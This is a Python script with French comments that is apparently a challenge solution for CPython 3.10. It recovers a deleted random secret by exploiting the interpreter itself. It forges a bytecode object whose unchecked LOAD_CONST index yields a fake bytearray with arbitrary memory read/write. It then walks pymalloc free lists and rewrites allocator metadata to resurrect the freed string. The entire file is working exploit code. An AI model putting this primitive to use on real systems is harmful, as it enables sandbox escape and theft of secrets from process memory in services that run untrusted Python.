```py -cwn
# CPython 3.10, 64 bits. Aucun import, pas d'id du secret. Testé sur Ubuntu 22.04.

# 1) Primitive mémoire : LOAD_CONST ne vérifie pas son index, donc un code
#    object forgé charge un faux bytearray qui couvre tout l'espace d'adressage.
def p64(x):
    return x.to_bytes(8, "little")

base = lambda: 0
consts = base.__code__.co_consts

def oob_loader(slot):
    k = (slot - id(consts) - 24) // 8 & 0xFFFFFFFF
    # EXTENDED_ARG x3, LOAD_CONST k, RETURN_VALUE
    bc = bytes([144, k >> 24 & 255, 144, k >> 16 & 255, 144, k >> 8 & 255, 100, k & 255, 83, 0])
    f = lambda: 0
    f.__code__ = base.__code__.replace(co_code=bc)
    return f

# refcnt, type, ob_size, ob_alloc, ob_bytes, ob_start, ob_exports
fake = p64(1 << 40) + p64(id(bytearray)) + p64(2**63 - 1) * 2 + p64(0) * 3
slot = p64(id(fake) + 32)
mem = oob_loader(id(slot) + 32)()

cell = p64(0)
cell_addr = id(cell) + 32
get = oob_loader(cell_addr)

def u32(a):
    return mem[a] | mem[a + 1] << 8 | mem[a + 2] << 16 | mem[a + 3] << 24

def u64(a):
    return u32(a) | u32(a + 4) << 32

def w(a, v, n):
    for i in range(n):
        mem[a + i] = v >> 8 * i & 255

# 2) pymalloc (obmalloc.c) : pools de 16 Kio, une liste libre par pool.
#    pool : +0 count  +8 freeblock  +16 nextpool  +24 prevpool  +36 szidx
#    str libérée : +0 bloc libre suivant  +8 type  +16 longueur  +32 état  +48 caractères
MASK = 0x3FFF
STR = id(str)
HEX = set(b"0123456789abcdef")
# Les adresses sont prises maintenant : ensuite, toute allocation peut réutiliser le bloc libéré.
KEEP = [object() for _ in range(64)]
SEEDS = [id(o) for o in KEEP]

def find_sentinel():
    # Remonter l'anneau des pools depuis un objet vivant jusqu'à usedpools[] dans l'interpréteur.
    for a in SEEDS:
        p = a & ~MASK
        if u64(p + 8) and u32(p):
            q = u64(p + 16)
            while q & MASK == 0:
                q = u64(q + 16)
            return q - 16 * u32(p + 36)

def scan():
    # Parcourir chaque liste libre (classes 64..512) jusqu'à trouver une str libérée.
    s0 = find_sentinel()
    for j in range(3, 32):
        s = s0 + 16 * j
        p = u64(s + 16)
        while p != s:
            prev, b = 0, u64(p + 8)
            while p < b < p + MASK:
                n = u64(b + 16)
                if u64(b + 8) == STR and mem[b + 32] == 0xE4 and 0 < n <= 16 * j - 33:
                    if all(mem[b + 48 + i] in HEX for i in range(n)):
                        return p, prev, b
                prev, b = b, u64(b)
            p = u64(p + 16)

# 3) Défaire pymalloc_free() : retirer le bloc, remettre les compteurs, prendre une référence.
def resurrect(p, prev, b):
    nxt = u64(b)
    if prev:
        w(prev, nxt, 8)
    elif nxt:
        w(p + 8, nxt, 8)
    else:
        no = u32(p + 40)
        if no <= u32(p + 44):  # comme pymalloc_pool_extend()
            w(p + no, 0, 8)
            w(p + 8, p + no, 8)
            w(p + 40, no + 16 * u32(p + 36) + 16, 4)
        else:  # le pool est de nouveau plein : le retirer de l'anneau
            nx, pv = u64(p + 16), u64(p + 24)
            w(pv + 16, nx, 8)
            w(nx + 24, pv, 8)
            w(p + 8, 0, 8)
    w(p, u32(p) + 1, 4)
    w(b, 0, 8)  # ob_refcnt = 0, LOAD_CONST l'incrémente
    w(cell_addr, b, 8)
    return get()

# Valeur dynamique, supprimée au niveau module. Seul un entier salé est gardé.
a = open("/dev/urandom", "rb").read(16).hex()
check = hash((a, id(a)))
del a  # dernière référence : la str est libérée

recovered = resurrect(*scan())
print(recovered)
print("same_id", hash((recovered, id(recovered))) == check)  # same_id True
```
